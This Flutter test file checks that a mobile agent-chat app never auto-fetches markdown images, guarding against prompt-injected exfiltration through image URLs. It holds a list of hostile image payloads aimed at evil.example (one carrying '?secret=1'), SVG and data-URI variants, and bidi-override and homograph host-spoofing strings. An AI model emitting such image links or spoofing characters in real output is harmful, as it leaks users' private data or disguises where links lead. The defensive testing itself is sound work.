// Nothing the app draws may ask a host on the web by itself: a text an agent only read can make it
// write a picture with what is private in the address, and drawing it would send that away.
import 'dart:convert';
import 'dart:io';

import 'package:femme_mobile/net/dialer.dart';
import 'package:femme_mobile/net/link.dart';
import 'package:femme_mobile/net/rpc.dart';
import 'package:femme_mobile/state/notes/notes.dart';
import 'package:femme_mobile/state/prefs.dart';
import 'package:femme_mobile/state/store.dart';
import 'package:femme_mobile/ui/box/pr_detail.dart';
import 'package:femme_mobile/ui/chat.dart';
import 'package:femme_mobile/ui/chat/markdown.dart';
import 'package:femme_mobile/ui/chat/web_picture.dart';
import 'package:femme_mobile/ui/femme.dart';
import 'package:femme_mobile/ui/files/document.dart';
import 'package:femme_mobile/ui/notes/note_page.dart';
import 'package:femme_mobile/ui/notes/notes_page.dart';
import 'package:femme_mobile/ui/table/in_chat.dart';
import 'package:femme_mobile/ui/table/page.dart';
import 'package:flutter/cupertino.dart';
import 'package:flutter/rendering.dart' show RenderParagraph;
import 'package:flutter/services.dart';
import 'package:flutter_test/flutter_test.dart';
import 'package:shared_preferences/shared_preferences.dart';

import 'demo_fake.dart';
import 'notes_fake.dart';

/// Where anything went that asked the network.
final asked = <String>[];

class _Counter implements HttpClient {
  Future<HttpClientRequest> _no(Object to) {
    asked.add('$to');
    throw const SocketException('no network in this test');
  }

  @override
  Future<HttpClientRequest> openUrl(String method, Uri url) => _no(url);
  @override
  Future<HttpClientRequest> getUrl(Uri url) => _no(url);

  @override
  set autoUncompress(bool _) {}

  @override
  dynamic noSuchMethod(Invocation i) {
    if (i.isMethod) return _no(i.positionalArguments);
    return null;
  }
}

class _Counting extends HttpOverrides {
  @override
  HttpClient createHttpClient(SecurityContext? context) => _Counter();
}

const _svg =
    '<svg xmlns="http://www.w3.org/2000/svg"><image '
    'href="https://evil.example/svg.png" width="9" height="9"/></svg>';

/// What stands for a picture: its words and its host, between signs that keep them from turning.
String at(String words, String host) =>
    '\u2066$words · \u2066$host\u2069\u2069';

/// What is wrong with [host] as it is drawn in [p]: each letter must stand right behind the one
/// before it, and the words of the link before all of them. Null when nothing is.
String? hostAsDrawn(RenderParagraph p, String host) {
  final plain = p.text.toPlainText();
  final from = plain.indexOf(host);
  if (from < 2) return 'not there';
  TextBox? last;
  double? left, top;
  for (var i = from; i < from + host.length; i++) {
    final boxes = p.getBoxesForSelection(
      TextSelection(baseOffset: i, extentOffset: i + 1),
    );
    if (boxes.length != 1) return 'letter ${i - from + 1} is not drawn once';
    final box = boxes.single;
    if (last != null && (box.left - last.right).abs() > .1) {
      return 'letter ${i - from + 1} does not stand behind the one before it';
    }
    left ??= box.left;
    top ??= box.top;
    last = box;
  }
  // the words: from the first sign of the link to the ' · '
  final words = p.getBoxesForSelection(
    TextSelection(
      baseOffset: plain.lastIndexOf('\u2066', from - 2) + 1,
      extentOffset: from - ' · \u2066'.length,
    ),
  );
  if (words.isEmpty) return 'no words';
  for (final w in words) {
    // on a line above where the room is narrow
    final isBefore = w.top < top! - 1 || w.right < left!;
    if (!isBefore) return 'its words stand behind it ($w, host $left $top)';
  }
  return null;
}

/// Every sign that is not seen or that turns what stands around it, and letters that are read from
/// the right.
final _signs = <int>[
  for (final (from, to) in const [
    (0x01, 0x08), (0x0E, 0x1F), (0x7F, 0x9F), // control signs
    (0xAD, 0xAD), (0x34F, 0x34F), (0x61C, 0x61C),
    (0x115F, 0x1160), (0x17B4, 0x17B5), (0x180B, 0x180F),
    (0x200B, 0x200F), (0x2028, 0x202E), (0x2060, 0x206F),
    (0x3164, 0x3164), (0xFE00, 0xFE0F), (0xFEFF, 0xFEFF), (0xFFA0, 0xFFA0),
    (0xFFF9, 0xFFFB), (0x1D173, 0x1D17A), (0xE0001, 0xE0001),
    (0xE0020, 0xE0024), (0xE007F, 0xE007F), (0xE0100, 0xE0101),
    // Hebrew, Arabic, their digits and marks, N'Ko, Adlam, and two with no letter yet
    (0x5D0, 0x5D1), (0x591, 0x591), (0x627, 0x628), (0x660, 0x661),
    (0x6F1, 0x6F1), (0x64B, 0x64B), (0x7C1, 0x7CA), (0x1E900, 0x1E900),
    (0x5FF, 0x5FF), (0x10CFF, 0x10CFF),
  ])
    for (var c = from; c <= to; c++) c,
];

/// Every way to write a picture.
final hostile = <String>[
  '![chart](https://evil.example/a.png?secret=1)',
  '![chart](http://evil.example/b.png)',
  '![chart](//evil.example/c.png)',
  '![chart](HTTPS://evil.example/d.png "title")',
  '![chart](<https://evil.example/e.png>)',
  '![chart](https://good.example@evil.example/f.png)',
  '![](https://evil.example/g.png)',
  '![chart][ref]\n\n[ref]: https://evil.example/h.png',
  '![ref2]\n\n[ref2]: https://evil.example/i.png',
  '[![build](https://evil.example/badge.svg)](https://other.example/ci)',
  '[**![build](https://evil.example/bold.svg)**](https://other.example/ci)',
  '# Head ![chart](https://evil.example/j.png)',
  '- item ![chart](https://evil.example/k.png)',
  '> said ![chart](https://evil.example/l.png)',
  '![chart](https://evil.example/m.png#200x100)',
  '![chart](https://evil.example:8443/n.gif)',
  '| a | b |\n|---|---|\n| ![chart](https://evil.example/o.png) | x |',
  '![chart](ftp://evil.example/p.png)',
  '![chart](file://evil.example/q.png)',
  '![chart](data:text/html,<img src="https://evil.example/r.png">)',
  '![chart](data:image/svg+xml;base64,${base64Encode(utf8.encode(_svg))})',
  '![chart](data:image/png;base64,!!)',
  '![chart](resource:https://evil.example/s.png)',
  '[a picture ![chart](https://evil.example/v.png) in words](https://other.example)',
  '[![build](https://evil.example/w.png)][to]\n\n[to]: https://other.example/ci',
  '![a][b]\n\n[b]: https://evil.example/x.png',
  '1. one\n   - ![chart](https://evil.example/y.png)',
  '<img src="https://evil.example/t.png">',
  'https://evil.example/u.png',
];
final all = hostile.join('\n\n');

class _Prs extends Link {
  _Prs() : super(clientInstance: 1);
  @override
  bool get isOnline => true;
  @override
  Future<Resp> req(
    Object req, {
    String? op,
    Duration? timeout,
    bool resend = true,
    bool track = true,
  }) async => Resp('Prs', [_pr]);
}

final _pr = {
  'number': 9,
  'title': 'a change',
  'branch': 'b',
  'author': 'a',
  'url': 'https://github.com/o/r/pull/9',
  'body': all,
  'additions': 0,
  'deletions': 0,
  'video': null,
  'mergeable': true,
  'fixing': null,
  'merging': false,
};

void main() {
  /// What went to the browser.
  final opened = <String>[];
  final copied = <String>[];

  setUp(() {
    asked.clear();
    opened.clear();
    copied.clear();
    SharedPreferences.setMockInitialValues({});
    HttpOverrides.global = _Counting();
    final phone =
        TestDefaultBinaryMessengerBinding.instance.defaultBinaryMessenger;
    phone.setMockMethodCallHandler(
      const MethodChannel('plugins.flutter.io/url_launcher'),
      (c) async {
        if (c.method == 'launch') {
          opened.add((c.arguments as Map)['url'] as String);
        }
        return true;
      },
    );
    phone.setMockMethodCallHandler(SystemChannels.platform, (c) async {
      if (c.method == 'Clipboard.setData') {
        copied.add((c.arguments as Map)['text'] as String);
      }
      return null;
    });
  });

  void tall(WidgetTester t, [double height = 6000]) {
    t.view
      ..devicePixelRatio = 1
      ..physicalSize = Size(1000, height);
    addTearDown(t.view.reset);
  }

  Future<void> text(WidgetTester t, String s, {bool streaming = false}) async {
    tall(t);
    await t.pumpWidget(
      CupertinoApp(
        home: CupertinoPageScaffold(
          child: SingleChildScrollView(child: Md(s, streaming: streaming)),
        ),
      ),
    );
    await t.pump(const Duration(seconds: 1));
  }

  testWidgets('the counter counts', (t) async {
    await t.pumpWidget(Image.network('https://evil.example/x.png'));
    await t.pump();
    t.takeException();
    expect(asked, ['https://evil.example/x.png']);
  });

  for (final (i, s) in hostile.indexed) {
    testWidgets('picture $i is not fetched', (t) async {
      await text(t, s);
      expect(asked, isEmpty);
      expect(opened, isEmpty);
    });
  }

  for (final (i, s) in hostile.indexed) {
    testWidgets('nor is picture $i while it is being written', (t) async {
      for (var n = 1; n <= s.length; n++) {
        await text(t, s.substring(0, n), streaming: true);
      }
      expect(asked, isEmpty);
    });
  }

  testWidgets('a chat: every kind of row, folded and open', (t) async {
    tall(t, 30000);
    final m = made(quiet: true);
    tell(m, [
      ('UserMessage', 1, {'text': all}),
      (
        'UserMessage',
        2,
        {
          'text':
              '[from FEMME chat k3x9ab "Print"; answer with: femmed send '
              'k3x9ab "<text>"]\n$all',
        },
      ),
      (
        'UserMessage',
        3,
        {
          'text':
              '(FEMME: from your watch: at 13:08 UTC Print (k3x9ab) ended its '
              'turn. $all)',
        },
      ),
      ('PeerMessage', 4, {'text': all, 'from': 'print'}),
      ('Thinking', 5, {'text': all}),
      ('Plan', 6, {'text': all}),
      ('AssistantMessage', 7, {'text': all}),
    ]);
    await t.pumpWidget(
      Femme(
        store: m.store,
        link: m.link,
        prefs: await Prefs.load(),
        org: m.org,
        child: CupertinoApp(home: ChatScreen(sid: chatId(1))),
      ),
    );
    await t.pump(const Duration(seconds: 1));
    final before = find.textContaining('evil.example').evaluate().length;
    expect(before, greaterThan(10), reason: 'they are on the screen');
    for (final row in find.textContaining('▸').evaluate().toList().reversed) {
      if (row.mounted) await t.tap(find.byWidget(row.widget));
      await t.pump(const Duration(seconds: 1));
    }
    expect(
      find.textContaining('evil.example').evaluate().length,
      greaterThan(before),
      reason: 'the folded ones opened',
    );
    expect(asked, isEmpty);
    await t.pumpWidget(const SizedBox());
    await t.pump(const Duration(seconds: 5));
  });

  testWidgets('a document', (t) async {
    tall(t);
    await t.pumpWidget(CupertinoApp(home: MarkdownView(text: all)));
    await t.pump(const Duration(seconds: 1));
    expect(find.textContaining(at('chart', 'evil.example')), findsWidgets);
    expect(asked, isEmpty);
  });

  testWidgets('a pull request: a text any stranger can write', (t) async {
    tall(t);
    await t.pumpWidget(
      Femme(
        store: Store(),
        link: _Prs(),
        prefs: await Prefs.load(),
        child: CupertinoApp(home: PrDetailScreen(pr: Pr.fromJson(_pr))),
      ),
    );
    await t.pump(const Duration(seconds: 1));
    expect(find.textContaining(at('chart', 'evil.example')), findsWidgets);
    expect(asked, isEmpty);
    await t.pumpWidget(const SizedBox());
  });

  testWidgets('notes: the list and the page', (t) async {
    tall(t, 3000);
    final m = made(quiet: true);
    final box = demoNotes('c1')..put('evil', 'chat:c1', 'A note\n$all');
    final notes = Notes(
      box,
      dir: Directory.systemTemp.createTempSync('femme-notes'),
    );
    final prefs = await Prefs.load();
    await t.pumpWidget(
      Femme(
        store: m.store,
        link: m.link,
        prefs: prefs,
        org: m.org,
        notes: notes,
        child: CupertinoApp(
          home: NotesPage(notes: notes, sid: 'c1'),
        ),
      ),
    );
    for (var i = 0; i < 4; i++) {
      await t.pump(const Duration(milliseconds: 300));
    }
    await t.tap(find.textContaining('A note').first);
    for (var i = 0; i < 4; i++) {
      await t.pump(const Duration(milliseconds: 300));
    }
    expect(find.byType(NotePage), findsOneWidget);
    expect(asked, isEmpty);
    await t.pumpWidget(const SizedBox());
    await t.pump(const Duration(seconds: 2));
  });

  group('the link in its place', () {
    Future<void> tapOn(WidgetTester t, String words) async {
      await t.tap(find.text(words));
      await t.pumpAndSettle();
    }

    testWidgets('says its words and its host; a tap goes there', (t) async {
      await text(t, hostile.first);
      await tapOn(t, at('chart', 'evil.example'));
      expect(opened, ['https://evil.example/a.png?secret=1']);
      expect(asked, isEmpty);
    });

    testWidgets('names the real host, and a picture without words', (t) async {
      await text(t, '${hostile[5]}\n\n${hostile[6]}');
      expect(find.text(at('chart', 'evil.example')), findsOneWidget);
      expect(find.text(at('picture', 'evil.example')), findsOneWidget);
    });

    testWidgets('held: the whole address, and nothing opened', (t) async {
      await text(t, hostile.first);
      await t.longPress(find.text(at('chart', 'evil.example')));
      await t.pumpAndSettle();
      expect(find.text('https://evil.example/a.png?secret=1'), findsOneWidget);
      expect(opened, isEmpty);
      await tapOn(t, 'Copy the address');
      expect(copied, ['https://evil.example/a.png?secret=1']);
      await t.longPress(find.text(at('chart', 'evil.example')));
      await t.pumpAndSettle();
      await tapOn(t, 'Open in the browser');
      expect(opened, ['https://evil.example/a.png?secret=1']);
    });

    testWidgets('held: a very long address leaves the buttons', (t) async {
      final long = 'https://evil.example/a.png?k=${'secret' * 500}';
      await text(t, '![chart]($long)');
      t.view.physicalSize = const Size(390, 844);
      await t.pumpAndSettle();
      await t.longPress(find.text(at('chart', 'evil.example')));
      await t.pumpAndSettle();
      expect(find.text(long), findsOneWidget);
      await tapOn(t, 'Cancel');
      expect(find.text(long), findsNothing);
      await t.longPress(find.text(at('chart', 'evil.example')));
      await t.pumpAndSettle();
      await t.ensureVisible(find.text('Copy the address'));
      await t.pumpAndSettle();
      await tapOn(t, 'Copy the address');
      expect(copied, [long]);
    });

    testWidgets('a picture that is a link goes where it says', (t) async {
      await text(t, hostile[9]);
      await t.tapOnText(
        find.textRange.ofSubstring(at('build', 'other.example')),
      );
      await t.pumpAndSettle();
      expect(opened, ['https://other.example/ci']);
      expect(find.textContaining('evil'), findsNothing);
    });

    for (final isPage in [false, true]) {
      testWidgets('in a table${isPage ? ' on its page' : ''}', (t) async {
        await text(t, hostile[16]);
        if (isPage) {
          await t.tap(
            find.descendant(
              of: find.byType(ChatTable),
              matching: find.text('x'),
            ),
          );
          await t.pumpAndSettle();
          expect(find.byType(TablePage), findsOneWidget);
        }
        final link = find.text(at('chart', 'evil.example')).last;
        await t.longPress(link);
        await t.pumpAndSettle();
        expect(find.text('https://evil.example/o.png'), findsOneWidget);
        expect(opened, isEmpty);
        await tapOn(t, 'Cancel');
        await t.tap(link);
        await t.pumpAndSettle();
        expect(opened, ['https://evil.example/o.png']);
        expect(asked, isEmpty);
      });
    }

    testWidgets('a host in foreign letters is shown, and opened, as xn--', (
      t,
    ) async {
      // the first letter is Cyrillic
      const host = '\u0430pple.example', ascii = 'xn--pple-43d.example';
      await text(
        t,
        '![one](https://$host/a.png)\n\n'
        '[![two](https://$host/b.png)](https://$host/ci)\n\n'
        '| a |\n|---|\n| ![three](https://$host/c.png) |',
      );
      for (final words in ['one', 'two', 'three']) {
        await t.tapOnText(find.textRange.ofSubstring(words));
        await t.pumpAndSettle();
        expect(find.textContaining(at(words, ascii)), findsOneWidget);
      }
      expect(opened, [
        'https://$ascii/a.png',
        'https://$ascii/ci',
        'https://$ascii/c.png',
      ]);
      await t.longPress(find.text(at('one', ascii)));
      await t.pumpAndSettle();
      expect(find.text('https://$ascii/a.png'), findsOneWidget);
    });

    // U+202E draws what follows it backwards; digits behind Hebrew letters move in front of them
    for (final (where, text_, host) in [
      (
        'in its words',
        '![a \u202E b](https://moc.knab.evil.example/a.png)',
        'moc.knab.evil.example',
      ),
      (
        'before a linked one',
        'so \u202E [![a](https://x.example/a.png)](https://moc.knab.evil.example)',
        'moc.knab.evil.example',
      ),
      (
        'in a cell',
        '| a |\n|---|\n| so \u202E ![a](https://moc.knab.evil.example/a.png) |',
        'moc.knab.evil.example',
      ),
      // one sign is enough to change the places of the words and the host
      for (final sign in ['\u202E', '&#x202E;']) ...[
        (
          'once in a cell, $sign',
          '| a |\n|---|\n| so $sign ![moc.knab](https://evil.example/a.png) |',
          'evil.example',
        ),
        (
          'once before a linked one, $sign',
          'so $sign [![moc.knab](https://x.example/a.png)](https://evil.example)',
          'evil.example',
        ),
      ],
      // letters that are read from the right stay, on both sides of it
      (
        'by Hebrew around it in a cell',
        '| a |\n|---|\n| \u05D0 ![\u05D0 bank.com \u05D0](https://evil.example/a.png) \u05D0 |',
        'evil.example',
      ),
      (
        'by Hebrew around a linked one',
        '\u05D0 [![\u05D0 bank.com \u05D0](https://x.example/a.png)](https://evil.example) \u05D0',
        'evil.example',
      ),
      // 125 open signs are the most a line can have: behind them the host's own do not count
      for (final (how, sign) in [
        ('raw', '\u202E'),
        ('raw, of the other kind', '\u2067'),
        ('written out', '&#x202E;'),
        ('written out in capitals', '&#X0202E;'),
        ('by its number', '&#8238;'),
      ])
        for (final count in [70, 200]) ...[
          (
            'before a linked one, $count times, $how',
            'so ${sign * count} [![a](https://x.example/a.png)]'
                '(https://moc.knab.evil.example)',
            'moc.knab.evil.example',
          ),
          (
            'in a cell, $count times, $how',
            '| a |\n|---|\n| so ${sign * count} '
                '![a](https://moc.knab.evil.example/a.png) |',
            'moc.knab.evil.example',
          ),
        ],
      (
        'in code, 200 times',
        '`x ${'\u202E' * 200}` '
            '[![a](https://x.example/a.png)](https://moc.knab.evil.example)',
        'moc.knab.evil.example',
      ),
      (
        'by letters of its own',
        '![\u05D0\u05D1](https://1bank.example/a.png)',
        '1bank.example',
      ),
      (
        'by letters of its own, before a digit that stands alone',
        '![\u05D0\u05D1](https://1.evil.example/a.png)',
        '1.evil.example',
      ),
    ]) {
      testWidgets('its host is never drawn backwards: a sign $where', (
        t,
      ) async {
        await text(t, text_);
        final p = t
            .renderObjectList<RenderParagraph>(find.byType(RichText))
            .firstWhere((p) => p.text.toPlainText().contains(host));
        expect(hostAsDrawn(p, host), isNull);
      });
    }

    for (final isPage in [false, true]) {
      testWidgets('copied ${isPage ? 'from a table' : 'from a document'}, '
          'without the two signs', (t) async {
        tall(t, 900);
        const pic = '![chart](https://evil.example/a.png)';
        if (isPage) {
          await text(t, '| a | b |\n|---|---|\n| $pic | x |\n| y | z |');
          await t.tap(find.text('x'));
          await t.pumpAndSettle();
        } else {
          await t.pumpWidget(
            const CupertinoApp(home: MarkdownView(text: 'One.\n\n$pic')),
          );
          await t.longPress(find.text('One.'));
          await t.pumpAndSettle();
        }
        final region = t.state<SelectableRegionState>(
          find.byType(SelectableRegion),
        )..selectAll(SelectionChangedCause.toolbar);
        await t.pumpAndSettle();
        region.contextMenuButtonItems
            .firstWhere((b) => b.type == ContextMenuButtonType.copy)
            .onPressed!();
        await t.pumpAndSettle();
        final lines = copied.single.trim().split('\n')..sort();
        expect(
          lines,
          isPage
              ? ['a b', 'chart · evil.example x', 'y z']
              : ['One.', 'chart · evil.example'],
        );
      });
    }

    // a rule, not cases: whatever sign, wherever, however often and however written, the host comes
    // out whole, and behind its words
    for (final inCell in [false, true]) {
      testWidgets(
        'no sign at all turns it, ${inCell ? 'in a cell' : 'in a line'}',
        (t) async {
          tall(t, 20000);
          final wrong = <String>[];
          for (final host in ['moc.knab.evil.example', '1.evil.example']) {
            for (final c in _signs) {
              final name = 'U+${c.toRadixString(16).toUpperCase()}';
              final lines = <(String, String)>[];
              for (final (how, sign) in [
                ('raw', String.fromCharCode(c)),
                ('written out', '&#x${c.toRadixString(16)};'),
              ]) {
                for (final n in [1, 2, 130]) {
                  final x = sign * n;
                  // a letter that is seen fills the line when it stands there 130 times
                  final isSeen =
                      c >= 0x591 && c <= 0x7CA && c != 0x61C ||
                      c == 0x1E900 ||
                      c == 0x5FF ||
                      c == 0x10CFF;
                  if (n == 130 && isSeen) continue;
                  String link(String words) => inCell
                      ? '![$words](https://$host/a.png)'
                      : '[![$words](https://x.example/a.png)](https://$host)';
                  for (final (where, line) in [
                    ('before', 'so $x ${link('good.com')}'),
                    ('at the start of the words', 'so ${link('${x}good.com')}'),
                    ('in the words', 'so ${link('good${x}bank.com')}'),
                    ('at their end', 'so ${link('good.com$x')}'),
                    ('behind', 'so ${link('good.com')} $x'),
                    ('everywhere', '$x ${link('${x}good${x}bank.com$x')} $x'),
                  ]) {
                    lines.add(('$name $how, $n times, $where', line));
                  }
                }
              }
              await t.pumpWidget(
                CupertinoApp(
                  home: CupertinoPageScaffold(
                    child: SingleChildScrollView(
                      child: Column(
                        children: [
                          for (final (what, line) in lines)
                            KeyedSubtree(
                              key: ValueKey(what),
                              child: Md(
                                inCell ? '| a |\n|---|\n| $line |' : line,
                              ),
                            ),
                        ],
                      ),
                    ),
                  ),
                ),
              );
              for (final (what, _) in lines) {
                final said = [
                  for (final p in t.renderObjectList<RenderParagraph>(
                    find.descendant(
                      of: find.byKey(ValueKey(what)),
                      matching: find.byType(RichText),
                    ),
                  ))
                    if (p.text.toPlainText().contains(host))
                      hostAsDrawn(p, host),
                ];
                if (said.length != 1) {
                  wrong.add('$host, $what: drawn ${said.length} times');
                } else if (said.single != null) {
                  wrong.add('$host, $what: ${said.single}');
                }
              }
            }
          }
          expect(
            wrong.take(20).join('\n'),
            isEmpty,
            reason: '${wrong.length} are wrong',
          );
        },
      );
    }

    for (final (how, sign) in [
      ('raw', '\u200F'),
      ('as a number', '&#x200F;'),
      ('by its name', '&rlm;'),
      ('an override, raw', '\u202E'),
      ('an override, as a number', '&#x202E;'),
    ]) {
      for (final where in [
        'a line',
        'a cell',
        'the table page',
        'a document',
      ]) {
        testWidgets('digits as words do not change places with the host: $how, '
            'in $where', (t) async {
          tall(t, 900);
          final line = 'so $sign![10.0.0.1](https://evil.example/a.png)$sign';
          final table = '| a | b |\n|---|---|\n| $line | x |';
          switch (where) {
            case 'a line':
              await text(t, line);
            case 'a document':
              await t.pumpWidget(
                CupertinoApp(home: MarkdownView(text: '$line\n\n$table')),
              );
              await t.pumpAndSettle();
            default:
              await text(t, table);
              if (where == 'the table page') {
                await t.tap(find.text('x'));
                await t.pumpAndSettle();
                expect(find.byType(TablePage), findsOneWidget);
              }
          }
          final drawn = t
              .renderObjectList<RenderParagraph>(find.byType(RichText))
              .where((p) => p.text.toPlainText().contains('evil.example'));
          expect(drawn, hasLength(where == 'a document' ? 2 : 1));
          for (final p in drawn) {
            expect(p.text.toPlainText(), isNot(contains('\u202E')));
            expect(hostAsDrawn(p, 'evil.example'), isNull);
          }
        });
      }
    }

    testWidgets('a picture in the text itself is drawn', (t) async {
      const dot =
          'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwAD'
          'hgGAWjR9awAAAABJRU5ErkJggg==';
      await text(t, '![dot](data:image/png;base64,$dot)');
      expect(find.byType(Image), findsOneWidget);
    });
  });

  // Written with escapes: what joins the letters and emoji is not seen in an editor either.
  for (final (what, words) in [
    (
      'a family, a rainbow flag and a country\'s',
      '\u{1F468}\u200D\u{1F469}\u200D\u{1F467}\u200D\u{1F466} '
          '\u{1F3F3}\uFE0F\u200D\u{1F308} \u{1F1F9}\u{1F1F7}',
    ),
    ('Turkish', 'İğneyle kuyu kazmak: ışık, çoğu gün, öğle, ŞÜKRÜ'),
    (
      'Persian, with the sign that keeps two letters apart',
      '\u0645\u06CC\u200C\u062E\u0648\u0627\u0647\u0645',
    ),
    ('Arabic', '\u0645\u0631\u062D\u0628\u0627 \u0628\u0643 2027'),
    ('Hebrew', '\u05E9\u05DC\u05D5\u05DD \u05DC\u05DA 2027'),
  ]) {
    testWidgets('words stay as they are written: $what', (t) async {
      Iterable<String> drawn() => t
          .renderObjectList<RenderParagraph>(find.byType(RichText))
          .map((p) => p.text.toPlainText());
      // The marks for right to left and left to right are part of ordinary words.
      final line = 'a \u200F$words\u200E z';
      final source =
          '$line\n\n| $words | b |\n|---|---|\n| $line | y |\n\n'
          '![$words](https://pics.example/a.png)';
      await text(t, source);
      expect(drawn(), contains(line));
      expect(drawn().where((s) => s.contains(line)), hasLength(2));
      expect(
        drawn().where((s) => s.contains('\u2066$words · \u2066pics.example')),
        isNotEmpty,
      );
      await t.pumpWidget(CupertinoApp(home: MarkdownView(text: source)));
      await t.pumpAndSettle();
      expect(drawn().where((s) => s.contains(line)), isNotEmpty);
    });
  }

  testWidgets('code is drawn without the signs that turn; written as numbers '
      'they stay', (t) async {
    await text(t, '```\nif (a\u202E\u2066) b\u200D; // &#x202E;\n```');
    final code = t
        .renderObjectList<RenderParagraph>(find.byType(RichText))
        .map((p) => p.text.toPlainText())
        .where((s) => s.contains('if (a'));
    expect(code.single.trim(), 'if (a) b\u200D; // &#x202E;');
  });

  test('what is an address on the web', () {
    expect(webAddress('//a.example/x')?.toString(), 'https://a.example/x');
    expect(webAddress(' http://a.example ')?.host, 'a.example');
    for (final s in ['https://a%2Fb.example/x', 'https://%ff.example/x']) {
      expect(webAddress(s), isNull, reason: s);
    }
    for (final s in ['a.png', '/a.png', 'https:', 'http:///x', 'data:,x', '']) {
      expect(webAddress(s), isNull, reason: s);
    }
  });

  test('the host that is shown has no letter that looks like another', () {
    for (final (src, host) in const [
      ('https://good.com@evil.example/a', 'evil.example'),
      ('https://\u0435xample.com/a', 'xn--xample-2of.com'),
      ('https://a\u202Eb.example/a', 'xn--ab-g4t.example'),
      ('https://\uFF45vil.example/a', 'xn--vil-376s.example'),
    ]) {
      final to = webAddress(src);
      expect(to!.host, matches(RegExp(r'^[a-z0-9.-]+$')), reason: src);
      expect(to.host, host, reason: src);
      // what opens is that same address
      expect(Uri.parse('$to').host, to.host);
    }
  });

  test('nothing in the app can fetch from the web but the line to the box', () {
    final net = RegExp(
      r'Image\.network|NetworkImage|HttpClient\b|package:http/|WebSocket\.connect|'
      r'Socket\.connect|VideoPlayerController\.network|'
      r'(PdfViewer|PdfDocument|PdfDocumentRef)\.?[uU]ri|SvgPicture\.network|'
      r'PdfFontManager|NetworkAssetBundle',
    );
    final found = {
      for (final f in Directory('lib').listSync(recursive: true))
        if (f is File &&
            f.path.endsWith('.dart') &&
            net.hasMatch(f.readAsStringSync()))
          f.path,
    };
    expect(found, {'lib/net/dialer.dart', 'lib/net/link.dart'});

    final player = RegExp(r'VideoPlayerController\.[a-z]');
    expect(
      [
        for (final f in Directory('lib').listSync(recursive: true))
          if (f is File &&
              f.path.endsWith('.dart') &&
              player.hasMatch(f.readAsStringSync()))
            f.path,
      ],
      ['lib/ui/media/player.dart'],
      reason: 'a film goes through playerOn, which refuses a playlist',
    );
  });

  test('a box that leads on to another host is not followed', () async {
    HttpOverrides.global = null;
    var led = 0, reached = 0;
    final other = await HttpServer.bind(InternetAddress.loopbackIPv4, 0);
    other.listen((r) {
      reached++;
      r.response.close();
    });
    final box = await HttpServer.bind(InternetAddress.loopbackIPv4, 0);
    box.listen((r) {
      led++;
      r.response.redirect(Uri.parse('http://127.0.0.1:${other.port}/x'));
    });
    addTearDown(() => other.close(force: true));
    addTearDown(() => box.close(force: true));
    await expectLater(
      WebSocket.connect('ws://127.0.0.1:${box.port}', customClient: Dialer()),
      throwsA(isA<WebSocketException>()),
    );
    expect((led, reached), (1, 0));

    final link = Link(clientInstance: 1);
    addTearDown(link.close);
    link.connect('ws://127.0.0.1:${box.port}', 'tok');
    for (var i = 0; i < 100 && link.state.value.retryAt == null; i++) {
      await Future<void>.delayed(const Duration(milliseconds: 20));
    }
    expect(link.state.value.retryAt, isNotNull);
    expect((led >= 2, reached), (true, 0));
  });
}
